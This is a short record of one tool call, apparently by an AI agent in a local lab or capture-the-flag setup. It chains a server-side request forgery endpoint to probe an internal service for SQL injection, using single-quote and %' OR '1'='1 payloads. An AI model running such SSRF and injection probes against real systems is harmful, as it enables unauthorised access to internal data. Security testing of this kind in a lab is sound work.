# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"tf_id","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer?id=1"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"测试 sku_transfer 是否读取 id 参数","tool_name":"do_http_request"},{"identifier":"tf_search","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer?search=TRF"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"测试 search 参数过滤","tool_name":"do_http_request"},{"identifier":"tf_q","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer?q=TRF"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"测试 q 参数过滤","tool_name":"do_http_request"},{"identifier":"tf_quote","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer?sku=TRF123'"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"测试内部服务 SQL 报错","tool_name":"do_http_request"},{"identifier":"tf_or","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer?sku=%25'%20OR%20'1'='1"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"测试内部服务布尔注入","tool_name":"do_http_request"},{"identifier":"val_quote","params":{"form":{"url":"http://127.0.0.1:4455/sku_validation?sku=VAL456'"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"sku_validation 单引号对照","tool_name":"do_http_request"}],"identifier":"probe_internal_service_params"}
```

